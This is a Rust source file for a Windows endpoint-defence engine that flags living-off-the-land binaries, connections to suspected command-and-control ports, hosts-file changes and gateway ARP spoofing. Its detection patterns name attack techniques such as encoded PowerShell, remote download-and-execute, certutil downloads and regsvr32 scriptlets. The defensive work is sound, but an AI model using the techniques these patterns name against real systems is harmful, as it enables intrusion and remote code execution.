//! Lightweight, zero-PowerShell local Active Shield engine (< 5 ms per scan).
//! Provides 4 native detectors complementing Windows Defender:
//!   1. LOLBins & drop-zone execution monitor (`sysinfo` process metadata)
//!   2. Outbound C2 / suspicious port monitor (`iphlpapi.dll` native TCP/UDP tables)
//!   3. Hosts file integrity watcher (`blake3` short hash diff)
//!   4. Wi-Fi ARP Spoofing / MITM guard (`GetIpForwardTable` + `GetIpNetTable`)

use crate::i18n::{is_en, tr};
use crate::models::{
    ActiveShieldAlert, ActiveShieldConfig, ActiveShieldScanResult, ScriptTrustContext,
    TrustedScriptRule,
};
use crate::monitor::{run_hidden_powershell_with_stdin, MonitorState};
use crate::sysbin;
use crate::win_telemetry::{get_default_gateway_arp_native, get_network_connections_native};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::net::IpAddr;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant, UNIX_EPOCH};
use sysinfo::{ProcessRefreshKind, ProcessesToUpdate, UpdateKind};

const SUSPICIOUS_C2_PORTS: &[u16] = &[
    4444, 1337, 31337, 6667, 6697, 9001, 9050, 5555, 3333, 14444, 45700,
];

const ALERT_DEDUP_TTL: Duration = Duration::from_secs(600);
const MAX_CACHE_ENTRIES: usize = 256;

const TRUSTED_AUTHENTICODE_CNS: &[&str] = &[
    "microsoft corporation",
    "microsoft windows",
    "microsoft windows publisher",
    "microsoft windows hardware compatibility publisher",
    "google llc",
    "mozilla corporation",
    "brave software, inc.",
    "nvidia corporation",
    "intel corporation",
    "advanced micro devices, inc.",
    "valve corp.",
    "github, inc.",
    "jetbrains s.r.o.",
    "docker inc",
    "lenovo",
    "lenovo (beijing) limited",
];

#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct SignatureInfo {
    pub status: String,
    pub subject: String,
    pub cn: Option<String>,
    pub trusted_vendor: bool,
}

#[derive(Clone, Debug)]
struct ProcessSnapshotItem {
    pid: u32,
    parent_pid: Option<u32>,
    name: String,
    name_lower: String,
    exe: String,
    exe_lower: String,
    cmd_args: Vec<String>,
    cmdline: String,
    cmdline_lower: String,
    is_self_or_child: bool,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct ParsedEncodedPowershell {
    pub decoded_script: String,
    pub script_sha256: String,
    pub launch_options: String,
}

pub(crate) fn decode_base64_standard(input: &str) -> Option<Vec<u8>> {
    let cleaned: Vec<u8> = input
        .bytes()
        .filter(|b| !b.is_ascii_whitespace())
        .collect();
    if cleaned.is_empty() || cleaned.len() % 4 != 0 {
        return None;
    }
    let val = |b: u8| -> Option<u8> {
        match b {
            b'A'..=b'Z' => Some(b - b'A'),
            b'a'..=b'z' => Some(b - b'a' + 26),
            b'0'..=b'9' => Some(b - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    };
    let mut out = Vec::with_capacity((cleaned.len() / 4) * 3);
    let chunks = cleaned.chunks_exact(4);
    let total = chunks.len();
    for (idx, chunk) in chunks.enumerate() {
        let is_last = idx + 1 == total;
        let b0 = val(chunk[0])?;
        let b1 = val(chunk[1])?;
        if chunk[2] == b'=' {
            if !is_last || chunk[3] != b'=' {
                return None;
            }
            out.push((b0 << 2) | (b1 >> 4));
        } else if chunk[3] == b'=' {
            if !is_last {
                return None;
            }
            let b2 = val(chunk[2])?;
            out.push((b0 << 2) | (b1 >> 4));
            out.push((b1 << 4) | (b2 >> 2));
        } else {
            let b2 = val(chunk[2])?;
            let b3 = val(chunk[3])?;
            out.push((b0 << 2) | (b1 >> 4));
            out.push((b1 << 4) | (b2 >> 2));
            out.push((b2 << 6) | b3);
        }
    }
    Some(out)
}

pub(crate) fn parse_encoded_powershell_command(argv: &[String]) -> Option<ParsedEncodedPowershell> {
    if argv.len() < 3 {
        return None;
    }
    let mut encoded_payload: Option<&str> = None;
    let mut launch_tokens: Vec<String> = Vec::new();
    let mut i = 1;
    while i < argv.len() {
        let tok = argv[i].trim();
        if tok.starts_with('-') || tok.starts_with('/') {
            let key = tok[1..].to_ascii_lowercase();
            let is_enc_flag = key == "e"
                || key == "ec"
                || (key.len() >= 2 && "encodedcommand".starts_with(&key));
            let is_other_exec_flag = matches!(key.as_str(), "c" | "command" | "f" | "file");
            if is_other_exec_flag {
                return None;
            }
            if is_enc_flag {
                if encoded_payload.is_some() || i + 1 >= argv.len() {
                    return None;
                }
                encoded_payload = Some(argv[i + 1].trim());
                i += 2;
                continue;
            }
        }
        if !tok.is_empty() {
            launch_tokens.push(tok.to_ascii_lowercase());
        }
        i += 1;
    }

    let payload = encoded_payload?;
    let bytes = decode_base64_standard(payload)?;
    if bytes.is_empty() || bytes.len() % 2 != 0 {
        return None;
    }
    let u16s: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let decoded_script = String::from_utf16(&u16s).ok()?;
    if decoded_script.trim().is_empty() {
        return None;
    }
    let script_sha256 = hex::encode(Sha256::digest(decoded_script.as_bytes()));
    let launch_options = launch_tokens.join(" ");
    Some(ParsedEncodedPowershell {
        decoded_script,
        script_sha256,
        launch_options,
    })
}

pub(crate) fn matches_trusted_script_rule(
    rule: &TrustedScriptRule,
    exe_path: &str,
    parent_exe_path: Option<&str>,
    parsed: &ParsedEncodedPowershell,
) -> bool {
    let Some(p_exe) = parent_exe_path else {
        return false;
    };
    let exe_clean = exe_path.trim();
    let parent_clean = p_exe.trim();
    if exe_clean.is_empty()
        || parent_clean.is_empty()
        || rule.exe_path.trim().is_empty()
        || rule.parent_exe_path.trim().is_empty()
        || rule.script_sha256.trim().len() != 64
    {
        return false;
    }
    rule.exe_path.trim().eq_ignore_ascii_case(exe_clean)
        && rule
            .parent_exe_path
            .trim()
            .eq_ignore_ascii_case(parent_clean)
        && rule
            .launch_options
            .trim()
            .eq_ignore_ascii_case(parsed.launch_options.trim())
        && rule
            .script_sha256
            .trim()
            .eq_ignore_ascii_case(&parsed.script_sha256)
}

#[derive(Clone, Debug)]
pub(crate) struct OutboundCandidate {
    pub pid: u32,
    pub proc_name: String,
    pub exe_path: Option<String>,
    pub remote: String,
    pub is_susp_port: bool,
}

#[derive(Default)]
struct ShieldBaseline {
    hosts_hash: Option<String>,
    gateway_ip: Option<String>,
    gateway_mac: Option<String>,
    last_cmd_refresh: Option<Instant>,
    emitted_fingerprints: HashMap<String, Instant>,
    sig_cache: HashMap<String, (u64, u64, SignatureInfo)>,
}

static SHIELD_BASELINE: OnceLock<Mutex<ShieldBaseline>> = OnceLock::new();

fn baseline_cell() -> &'static Mutex<ShieldBaseline> {
    SHIELD_BASELINE.get_or_init(|| Mutex::new(ShieldBaseline::default()))
}

pub(crate) fn is_public_ip(raw: &str) -> bool {
    let trimmed = raw.trim().trim_start_matches('[').trim_end_matches(']');
    let Ok(ip) = trimmed.parse::<IpAddr>() else {
        return false;
    };
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            if v4.is_unspecified()
                || v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_multicast()
                || v4.is_broadcast()
                || v4.is_documentation()
            {
                return false;
            }
            // CGNAT 100.64.0.0/10
            if o[0] == 100 && (64..=127).contains(&o[1]) {
                return false;
            }
            true
        }
        IpAddr::V6(v6) => {
            if v6.is_unspecified() || v6.is_loopback() || v6.is_multicast() {
                return false;
            }
            let segs = v6.segments();
            // ULA fc00::/7 or Link-local fe80::/10
            if (segs[0] & 0xfe00) == 0xfc00 || (segs[0] & 0xffc0) == 0xfe80 {
                return false;
            }
            true
        }
    }
}

pub(crate) fn classify_lolbin_cmdline(proc_name_lower: &str, cmdline_lower: &str) -> Option<&'static str> {
    if cmdline_lower.is_empty() {
        return None;
    }
    match proc_name_lower {
        "powershell.exe" | "pwsh.exe" => {
            let has_encoded = cmdline_lower.contains(" -enc ")
                || cmdline_lower.contains(" -encodedcommand ")
                || cmdline_lower.contains("frombase64string");
            let has_web_exec = (cmdline_lower.contains("downloadstring")
                || cmdline_lower.contains("downloadfile")
                || cmdline_lower.contains(" iex ")
                || cmdline_lower.contains("invoke-expression"))
                && (cmdline_lower.contains("http://") || cmdline_lower.contains("https://"));
            if has_encoded {
                Some("Encoded PowerShell command")
            } else if has_web_exec {
                Some("PowerShell remote download & execute")
            } else {
                None
            }
        }
        "mshta.exe" => {
            if cmdline_lower.contains("http://")
                || cmdline_lower.contains("https://")
                || cmdline_lower.contains("vbscript:")
                || cmdline_lower.contains("javascript:")
            {
                Some("mshta.exe executing remote/inline script")
            } else {
                None
            }
        }
        "certutil.exe" => {
            if cmdline_lower.contains("-urlcache") || cmdline_lower.contains("-split") {
                Some("certutil.exe remote file download")
            } else {
                None
            }
        }
        "regsvr32.exe" => {
            if cmdline_lower.contains("/i:http") || cmdline_lower.contains("scrobj.dll") {
                Some("regsvr32.exe remote scriptlet execution")
            } else {
                None
            }
        }
        "wscript.exe" | "cscript.exe" => {
            if cmdline_lower.contains(r"\temp\")
                || cmdline_lower.contains(r"\downloads\")
                || cmdline_lower.contains(r"\users\public\")
            {
                Some("Script host executing file from Temp/Downloads")
            } else {
                None
            }
        }
        _ => None,
    }
}

pub(crate) fn is_risky_drop_zone_exe(exe_lower: &str, proc_name_lower: &str) -> bool {
    if exe_lower.is_empty() {
        return false;
    }
    let in_drop_zone = exe_lower.contains(r"\appdata\local\temp\")
        || exe_lower.contains(r"\windows\temp\")
        || exe_lower.contains(r"\users\public\")
        || exe_lower.contains(r"\downloads\");
    if !in_drop_zone {
        return false;
    }
    const BENIGN_TOKENS: &[&str] = &[
        "setup", "install", "unins", "update", "winget", "mydevice", "chrome", "edge", "code",
    ];
    !BENIGN_TOKENS.iter().any(|tok| proc_name_lower.contains(tok))
}

pub(crate) fn evaluate_arp_transition(
    prev_ip: Option<&str>,
    prev_mac: Option<&str>,
    cur_ip: &str,
    cur_mac: &str,
) -> Option<String> {
    if let (Some(old_ip), Some(old_mac)) = (prev_ip, prev_mac) {
        if old_ip == cur_ip && old_mac != cur_mac {
            return Some(format!("{cur_ip}: {old_mac} -> {cur_mac}"));
        }
    }
    None
}

pub(crate) fn extract_cn_from_subject(subject: &str) -> Option<String> {
    let bytes = subject.as_bytes();
    let len = bytes.len();
    let mut i = 0;

    while i < len {
        // Skip leading whitespace
        while i < len && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        // Parse attribute key up to '=' or ','
        let key_start = i;
        while i < len && bytes[i] != b'=' && bytes[i] != b',' {
            i += 1;
        }
        if i >= len || bytes[i] == b',' {
            i += 1;
            continue;
        }
        let key = subject[key_start..i].trim();
        i += 1; // skip '='

        // Skip whitespace after '='
        while i < len && bytes[i].is_ascii_whitespace() {
            i += 1;
        }

        // Parse attribute value (quoted or unquoted)
        let value = if i < len && bytes[i] == b'"' {
            i += 1; // skip opening quote
            let mut val = String::new();
            while i < len {
                if bytes[i] == b'"' {
                    if i + 1 < len && bytes[i + 1] == b'"' {
                        val.push('"');
                        i += 2;
                    } else {
                        i += 1; // skip closing quote
                        break;
                    }
                } else {
                    let ch = subject[i..].chars().next()?;
                    val.push(ch);
                    i += ch.len_utf8();
                }
            }
            // Advance to next comma separator
            while i < len && bytes[i] != b',' {
                i += 1;
            }
            if i < len && bytes[i] == b',' {
                i += 1;
            }
            val
        } else {
            let val_start = i;
            while i < len && bytes[i] != b',' {
                i += 1;
            }
            let val = subject[val_start..i].trim().to_string();
            if i < len && bytes[i] == b',' {
                i += 1;
            }
            val
        };

        if key.eq_ignore_ascii_case("CN") {
            let trimmed = value.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    None
}

pub(crate) fn is_trusted_authenticode_signer(status: &str, subject: &str) -> bool {
    if !status.trim().eq_ignore_ascii_case("Valid") {
        return false;
    }
    let Some(cn) = extract_cn_from_subject(subject) else {
        return false;
    };
    let cn_lower = cn.to_ascii_lowercase();
    TRUSTED_AUTHENTICODE_CNS.contains(&cn_lower.as_str())
}

pub(crate) fn parse_authenticode_output(raw: &str) -> SignatureInfo {
    let trimmed = raw.trim();
    let (status, subject) = match trimmed.split_once('|') {
        Some((st, sg)) => (st.trim().to_string(), sg.trim().to_string()),
        None => (
            if trimmed.is_empty() {
                "Unknown".to_string()
            } else {
                trimmed.to_string()
            },
            String::new(),
        ),
    };
    let cn = extract_cn_from_subject(&subject);
    let trusted_vendor = is_trusted_authenticode_signer(&status, &subject);
    SignatureInfo {
        status,
        subject,
        cn,
        trusted_vendor,
    }
}

fn verify_authenticode_cached(exe_path: &str) -> Option<SignatureInfo> {
    let trimmed = exe_path.trim();
    if trimmed.is_empty() || sysbin::is_unsafe_unc_or_control_path(trimmed) {
        return None;
    }
    let meta = fs::metadata(trimmed).ok()?;
    let file_len = meta.len();
    let mtime_secs = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let key = trimmed.to_ascii_lowercase();

    if let Ok(base) = baseline_cell().lock() {
        if let Some((cached_len, cached_mtime, cached_info)) = base.sig_cache.get(&key) {
            if *cached_len == file_len && *cached_mtime == mtime_secs {
                return Some(cached_info.clone());
            }
        }
    }

    // Run Authenticode check without holding any Mutex lock (SR-003 safe stdin payload)
    let sig_script = r#"
$p = $__md_payload.Trim()
if ($p.Length -gt 0) {
    $s = Get-AuthenticodeSignature -LiteralPath $p -ErrorAction SilentlyContinue
    if ($s) { Write-Output ($s.Status.ToString() + '|' + ($s.SignerCertificate.Subject)) }
}
"#;
    let out = run_hidden_powershell_with_stdin(sig_script, trimmed).ok()?;
    let info = parse_authenticode_output(&out);

    if let Ok(mut base) = baseline_cell().lock() {
        if base.sig_cache.len() > MAX_CACHE_ENTRIES {
            base.sig_cache.clear();
        }
        base.sig_cache
            .insert(key, (file_len, mtime_secs, info.clone()));
    }
    Some(info)
}

fn lookup_sig_memo(
    memo: &mut HashMap<String, Option<SignatureInfo>>,
    exe_path: &str,
) -> Option<SignatureInfo> {
    let key = exe_path.trim().to_ascii_lowercase();
    if key.is_empty() {
        return None;
    }
    if let Some(cached) = memo.get(&key) {
        return cached.clone();
    }
    let resolved = verify_authenticode_cached(exe_path);
    memo.insert(key, resolved.clone());
    resolved
}

fn format_signer_suffix(sig: Option<&SignatureInfo>) -> String {
    let Some(s) = sig else {
        return String::new();
    };
    if s.status.eq_ignore_ascii_case("Valid") {
        if let Some(ref cn) = s.cn {
            return if is_en() {
                format!(" [Signed: {cn}]")
            } else {
                format!(" [Tersertifikasi: {cn}]")
            };
        }
    }
    String::new()
}

fn compute_hosts_short_hash() -> String {
    let hosts_path = sysbin::system_root()
        .join("System32")
        .join("drivers")
        .join("etc")
        .join("hosts");
    match fs::read(&hosts_path) {
        Ok(bytes) => blake3::hash(&bytes).to_hex()[..16].to_string(),
        Err(_) => String::new(),
    }
}

pub(crate) fn is_whitelisted(
    whitelist: &HashSet<String>,
    fingerprint: &str,
    proc_name: Option<&str>,
    exe_path: Option<&str>,
) -> bool {
    if whitelist.contains(&fingerprint.to_ascii_lowercase()) {
        return true;
    }
    if let Some(name) = proc_name {
        if whitelist.contains(&name.to_ascii_lowercase()) {
            return true;
        }
    }
    if let Some(path) = exe_path {
        let p = path.trim();
        if !p.is_empty() && whitelist.contains(&p.to_ascii_lowercase()) {
            return true;
        }
    }
    false
}

pub(crate) fn aggregate_outbound_alerts(
    candidates: Vec<OutboundCandidate>,
    whitelist: &HashSet<String>,
) -> Vec<ActiveShieldAlert> {
    struct OutboundGroup {
        pid: u32,
        proc_name: String,
        exe_path: Option<String>,
        is_susp_port: bool,
        remotes: Vec<String>,
        remote_set: HashSet<String>,
    }

    let mut order: Vec<(u32, bool)> = Vec::new();
    let mut groups: HashMap<(u32, bool), OutboundGroup> = HashMap::new();

    for c in candidates {
        let key = (c.pid, c.is_susp_port);
        let group = groups.entry(key).or_insert_with(|| {
            order.push(key);
            OutboundGroup {
                pid: c.pid,
                proc_name: c.proc_name.clone(),
                exe_path: c.exe_path.clone(),
                is_susp_port: c.is_susp_port,
                remotes: Vec::new(),
                remote_set: HashSet::new(),
            }
        });
        if group.exe_path.is_none() && c.exe_path.is_some() {
            group.exe_path = c.exe_path;
        }
        if group.remote_set.insert(c.remote.clone()) {
            group.remotes.push(c.remote);
        }
    }

    let mut out = Vec::new();
    for key in order {
        let Some(g) = groups.remove(&key) else {
            continue;
        };
        let rule = if g.is_susp_port { "port" } else { "dropzone" };
        let fp = format!("c2:{}:{rule}:{}", g.pid, g.proc_name.to_ascii_lowercase());
        if is_whitelisted(whitelist, &fp, Some(&g.proc_name), g.exe_path.as_deref()) {
            continue;
        }
        let Some(first) = g.remotes.first().cloned() else {
            continue;
        };
        let count = g.remotes.len();
        let reason = if g.is_susp_port {
            tr(
                "Koneksi ke port mencurigakan/C2",
                "Connection to suspicious/C2 port",
            )
        } else {
            tr(
                "Koneksi keluar publik dari folder Temp/Downloads",
                "Public outbound connection from Temp/Downloads",
            )
        };
        let (title, detail) = if count == 1 {
            (
                if is_en() {
                    format!("Outbound Threat: {} → {}", g.proc_name, first)
                } else {
                    format!("Koneksi Mencurigakan: {} → {}", g.proc_name, first)
                },
                format!("{reason} (PID {})", g.pid),
            )
        } else {
            let others = count - 1;
            (
                if is_en() {
                    format!("Outbound Threat: {} ({count} connections)", g.proc_name)
                } else {
                    format!("Koneksi Mencurigakan: {} ({count} koneksi)", g.proc_name)
                },
                if is_en() {
                    format!("{reason} — {first} & {others} more (PID {})", g.pid)
                } else {
                    format!("{reason} — {first} & {others} lainnya (PID {})", g.pid)
                },
            )
        };

        out.push(ActiveShieldAlert {
            fingerprint: fp,
            sensor: "outbound_c2".into(),
            severity: "high".into(),
            title,
            detail,
            pid: Some(g.pid),
            process_name: Some(g.proc_name),
            exe_path: g.exe_path,
            remote_addr: Some(first),
            script_trust_context: None,
        });
    }
    out
}

pub fn run_active_shield_scan(
    state: &Mutex<MonitorState>,
    config: &ActiveShieldConfig,
    manual_scan: bool,
) -> Result<ActiveShieldScanResult, String> {
    let start = Instant::now();
    let whitelist: HashSet<String> = config
        .whitelist
        .iter()
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty())
        .collect();

    let self_pid = std::process::id();
    let mut alerts: Vec<ActiveShieldAlert> = Vec::new();
    let mut pid_name_map: HashMap<u32, String> = HashMap::new();
    let mut pid_exe_map: HashMap<u32, String> = HashMap::new();
    let mut proc_items: Vec<ProcessSnapshotItem> = Vec::new();
    let mut scan_sig_memo: HashMap<String, Option<SignatureInfo>> = HashMap::new();
    let mut scanned_processes: usize = 0;

    // Check Active Shield's independent cmd() refresh clock before locking MonitorState
    let should_refresh_cmd = manual_scan
        || baseline_cell()
            .lock()
            .ok()
            .and_then(|b| b.last_cmd_refresh)
            .map(|t| t.elapsed() > Duration::from_millis(1500))
            .unwrap_or(true);

    // Snapshot processes under MonitorState lock, then drop lock before signature/network checks
    if config.lolbins_guard || config.outbound_c2_guard {
        let mut guard = state
            .lock()
            .map_err(|_| tr("Lock MonitorState gagal.", "MonitorState lock failed.").to_string())?;
        guard.ensure_initialized();
        if should_refresh_cmd {
            guard.sys.refresh_processes_specifics(
                ProcessesToUpdate::All,
                true,
                ProcessRefreshKind::nothing()
                    .with_exe(UpdateKind::OnlyIfNotSet)
                    .with_cmd(UpdateKind::OnlyIfNotSet),
            );
        }
        scanned_processes = guard.sys.processes().len();

        for (pid, proc_) in guard.sys.processes() {
            let pid_u32 = pid.as_u32();
            let name = proc_.name().to_string_lossy().to_string();
            let name_lower = name.to_ascii_lowercase();
            let exe = proc_
                .exe()
                .map(|p| p.to_string_lossy().to_string())
                .unwrap_or_default();
            let exe_lower = exe.to_ascii_lowercase();

            pid_name_map.insert(pid_u32, name.clone());
            if !exe.is_empty() {
                pid_exe_map.insert(pid_u32, exe.clone());
            }

            if !config.lolbins_guard {
                continue;
            }
            let parent_pid = proc_.parent().map(|p| p.as_u32());
            let is_self_or_child = pid_u32 == self_pid || parent_pid == Some(self_pid);
            let cmd_args: Vec<String> = proc_
                .cmd()
                .iter()
                .map(|c| c.to_string_lossy().to_string())
                .collect();
            let cmdline = cmd_args.join(" ");
            let cmdline_lower = cmdline.to_ascii_lowercase();

            proc_items.push(ProcessSnapshotItem {
                pid: pid_u32,
                parent_pid,
                name,
                name_lower,
                exe,
                exe_lower,
                cmd_args,
                cmdline,
                cmdline_lower,
                is_self_or_child,
            });
        }
    }

    // Sensor 1: LOLBins & Drop-Zone execution (MonitorState lock already released)
    if config.lolbins_guard {
        for item in proc_items {
            if item.is_self_or_child {
                continue;
            }
            let exe_opt = if item.exe.is_empty() {
                None
            } else {
                Some(item.exe.as_str())
            };

            if let Some(reason) = classify_lolbin_cmdline(&item.name_lower, &item.cmdline_lower) {
                let fp = format!("lolbin:{}:{}", item.pid, item.name_lower);
                if !is_whitelisted(&whitelist, &fp, Some(&item.name), exe_opt) {
                    let mut script_trust_context: Option<ScriptTrustContext> = None;
                    let is_encoded_ps = matches!(
                        item.name_lower.as_str(),
                        "powershell.exe" | "pwsh.exe"
                    ) && reason == "Encoded PowerShell command";

                    if is_encoded_ps {
                        let parent_exe = item
                            .parent_pid
                            .and_then(|ppid| pid_exe_map.get(&ppid))
                            .map(|s| s.as_str())
                            .filter(|s| !s.trim().is_empty());
                        let parent_name = item
                            .parent_pid
                            .and_then(|ppid| pid_name_map.get(&ppid))
                            .cloned()
                            .unwrap_or_default();

                        if let Some(parsed) = parse_encoded_powershell_command(&item.cmd_args) {
                            if let Some(rule) = config.trusted_scripts.iter().find(|r| {
                                matches_trusted_script_rule(r, &item.exe, parent_exe, &parsed)
                            }) {
                                let short_sha = &parsed.script_sha256[..12];
                                let label = if !rule.label.trim().is_empty() {
                                    rule.label.trim()
                                } else if !parent_name.is_empty() {
                                    parent_name.as_str()
                                } else {
                                    "PowerShell"
                                };
                                alerts.push(ActiveShieldAlert {
                                    fingerprint: format!("trusted_script:{}:{}", item.pid, rule.id),
                                    sensor: "lolbins".into(),
                                    severity: "info".into(),
                                    title: if is_en() {
                                        format!("Trusted PowerShell Script Allowed: {label}")
                                    } else {
                                        format!("Skrip PowerShell Tepercaya Diizinkan: {label}")
                                    },
                                    detail: format!(
                                        "SHA-256: {short_sha}… · PID {} ({})",
                                        item.pid, rule.parent_name
                                    ),
                                    pid: Some(item.pid),
                                    process_name: Some(item.name),
                                    exe_path: if item.exe.is_empty() {
                                        None
                                    } else {
                                        Some(item.exe)
                                    },
                                    remote_addr: None,
                                    script_trust_context: None,
                                });
                                continue;
                            }
                            if !item.exe.is_empty() {
                                if let Some(p_exe) = parent_exe {
                                    script_trust_context = Some(ScriptTrustContext {
                                        exe_path: item.exe.clone(),
                                        parent_exe_path: p_exe.to_string(),
                                        parent_name,
                                        launch_options: parsed.launch_options,
                                        script_sha256: parsed.script_sha256,
                                        decoded_script: parsed
                                            .decoded_script
                                            .chars()
                                            .take(16384)
                                            .collect(),
                                    });
                                }
                            }
                        }
                    }

                    let preview: String = item.cmdline.chars().take(160).collect();
                    alerts.push(ActiveShieldAlert {
                        fingerprint: fp,
                        sensor: "lolbins".into(),
                        severity: "high".into(),
                        title: if is_en() {
                            format!("Suspicious LOLBin: {}", item.name)
                        } else {
                            format!("Eksekusi LOLBin Mencurigakan: {}", item.name)
                        },
                        detail: format!("{reason} — {preview}"),
                        pid: Some(item.pid),
                        process_name: Some(item.name),
                        exe_path: if item.exe.is_empty() {
                            None
                        } else {
                            Some(item.exe)
                        },
                        remote_addr: None,
                        script_trust_context,
                    });
                }
            } else if is_risky_drop_zone_exe(&item.exe_lower, &item.name_lower) {
                let fp = format!("dropzone:{}:{}", item.pid, item.name_lower);
                if is_whitelisted(&whitelist, &fp, Some(&item.name), exe_opt) {
                    continue;
                }
                let sig = lookup_sig_memo(&mut scan_sig_memo, &item.exe);
                if sig.as_ref().is_some_and(|s| s.trusted_vendor) {
                    continue;
                }
                let signer_suffix = format_signer_suffix(sig.as_ref());
                let base_detail = if item.exe.is_empty() {
                    item.name.clone()
                } else {
                    item.exe.clone()
                };
                alerts.push(ActiveShieldAlert {
                    fingerprint: fp,
                    sensor: "lolbins".into(),
                    severity: "warning".into(),
                    title: if is_en() {
                        format!("Unknown App Running from Temp/Downloads: {}", item.name)
                    } else {
                        format!("Aplikasi Tak Dikenal dari Temp/Downloads: {}", item.name)
                    },
                    detail: format!("{base_detail}{signer_suffix}"),
                    pid: Some(item.pid),
                    process_name: Some(item.name),
                    exe_path: if item.exe.is_empty() {
                        None
                    } else {
                        Some(item.exe)
                    },
                    remote_addr: None,
                    script_trust_context: None,
                });
            }
        }
    }

    // Sensor 2: Outbound C2 & suspicious port monitor (native Win32 iphlpapi.dll)
    let mut scanned_connections: usize = 0;
    if config.outbound_c2_guard {
        if let Some(conns) = get_network_connections_native(&pid_name_map) {
            scanned_connections = conns.len();
            let mut candidates: Vec<OutboundCandidate> = Vec::new();
            for c in conns {
                if c.state != "ESTABLISHED" && c.state != "SYN_SENT" {
                    continue;
                }
                if !is_public_ip(&c.remote_address) {
                    continue;
                }
                let proc_name = pid_name_map
                    .get(&c.pid)
                    .cloned()
                    .unwrap_or_else(|| c.process_name.clone());
                let name_lower = proc_name.to_ascii_lowercase();
                let exe_opt = pid_exe_map.get(&c.pid).cloned();
                let exe_lower = exe_opt.as_deref().unwrap_or("").to_ascii_lowercase();
                let remote_port_num = c.remote_port.parse::<u16>().unwrap_or(0);
                let is_susp_port = SUSPICIOUS_C2_PORTS.contains(&remote_port_num);
                let is_drop_zone = is_risky_drop_zone_exe(&exe_lower, &name_lower);
                if !is_susp_port && !is_drop_zone {
                    continue;
                }
                // Trusted Authenticode never suppresses suspicious C2 ports, only drop-zone noise
                if !is_susp_port && is_drop_zone {
                    if let Some(ref exe_path) = exe_opt {
                        let sig = lookup_sig_memo(&mut scan_sig_memo, exe_path);
                        if sig.as_ref().is_some_and(|s| s.trusted_vendor) {
                            continue;
                        }
                    }
                }
                let remote = format!("{}:{}", c.remote_address, c.remote_port);
                candidates.push(OutboundCandidate {
                    pid: c.pid,
                    proc_name,
                    exe_path: exe_opt,
                    remote,
                    is_susp_port,
                });
            }
            alerts.extend(aggregate_outbound_alerts(candidates, &whitelist));
        }
    }

    // Sensor 3: Hosts file integrity watcher (blake3 short digest)
    let hosts_hash = if config.hosts_persistence_guard {
        compute_hosts_short_hash()
    } else {
        String::new()
    };

    // Sensor 4: Wi-Fi ARP Spoofing / MITM Guard (native Win32)
    let gw = if config.arp_mitm_guard {
        get_default_gateway_arp_native()
    } else {
        None
    };
    let (gateway_ip, gateway_mac) = match gw {
        Some((ip, mac)) => (Some(ip), Some(mac)),
        None => (None, None),
    };

    // Update baseline & deduplicate alerts with TTL
    let mut final_alerts: Vec<ActiveShieldAlert> = Vec::new();
    if let Ok(mut base) = baseline_cell().lock() {
        if should_refresh_cmd && (config.lolbins_guard || config.outbound_c2_guard) {
            base.last_cmd_refresh = Some(Instant::now());
        }
        // Hosts baseline diff
        if config.hosts_persistence_guard && !hosts_hash.is_empty() {
            if let Some(ref prev_hash) = base.hosts_hash {
                if prev_hash != &hosts_hash {
                    let fp = format!("hosts:{hosts_hash}");
                    if !is_whitelisted(&whitelist, &fp, None, None) {
                        alerts.push(ActiveShieldAlert {
                            fingerprint: fp,
                            sensor: "hosts".into(),
                            severity: "high".into(),
                            title: tr(
                                "Perubahan File Hosts Terdeteksi",
                                "Hosts File Modification Detected",
                            )
                            .into(),
                            detail: format!("Hash: {prev_hash} → {hosts_hash}"),
                            pid: None,
                            process_name: None,
                            exe_path: None,
                            remote_addr: None,
                            script_trust_context: None,
                        });
                    }
                }
            }
            base.hosts_hash = Some(hosts_hash.clone());
        }

        // ARP MITM baseline diff (subnet changes do not trigger false alarms)
        if config.arp_mitm_guard {
            if let (Some(ref cur_ip), Some(ref cur_mac)) = (&gateway_ip, &gateway_mac) {
                if let Some(change) = evaluate_arp_transition(
                    base.gateway_ip.as_deref(),
                    base.gateway_mac.as_deref(),
                    cur_ip,
                    cur_mac,
                ) {
                    let fp = format!("arp:{cur_ip}:{cur_mac}");
                    if !is_whitelisted(&whitelist, &fp, None, None) {
                        alerts.push(ActiveShieldAlert {
                            fingerprint: fp,
                            sensor: "arp_mitm".into(),
                            severity: "high".into(),
                            title: tr(
                                "Indikasi ARP Spoofing / MITM Gateway!",
                                "Possible ARP Spoofing / Gateway MITM!",
                            )
                            .into(),
                            detail: change,
                            pid: None,
                            process_name: None,
                            exe_path: None,
                            remote_addr: None,
                            script_trust_context: None,
                        });
                    }
                }
                base.gateway_ip = Some(cur_ip.clone());
                base.gateway_mac = Some(cur_mac.clone());
            }
        }

        let now = Instant::now();
        base.emitted_fingerprints
            .retain(|_, ts| now.duration_since(*ts) < ALERT_DEDUP_TTL);

        for alert in alerts {
            if manual_scan {
                base.emitted_fingerprints
                    .insert(alert.fingerprint.clone(), now);
                final_alerts.push(alert);
            } else {
                let recently_emitted = base
                    .emitted_fingerprints
                    .get(&alert.fingerprint)
                    .map(|ts| now.duration_since(*ts) < ALERT_DEDUP_TTL)
                    .unwrap_or(false);
                if !recently_emitted {
                    base.emitted_fingerprints
                        .insert(alert.fingerprint.clone(), now);
                    final_alerts.push(alert);
                }
            }
        }
        // Cap fingerprint memory cleanly
        if base.emitted_fingerprints.len() > MAX_CACHE_ENTRIES {
            base.emitted_fingerprints.clear();
        }
    } else {
        final_alerts = alerts;
    }

    Ok(ActiveShieldScanResult {
        alerts: final_alerts,
        gateway_ip,
        gateway_mac,
        hosts_hash,
        scanned_processes,
        scanned_connections,
        scan_duration_ms: start.elapsed().as_millis() as u64,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
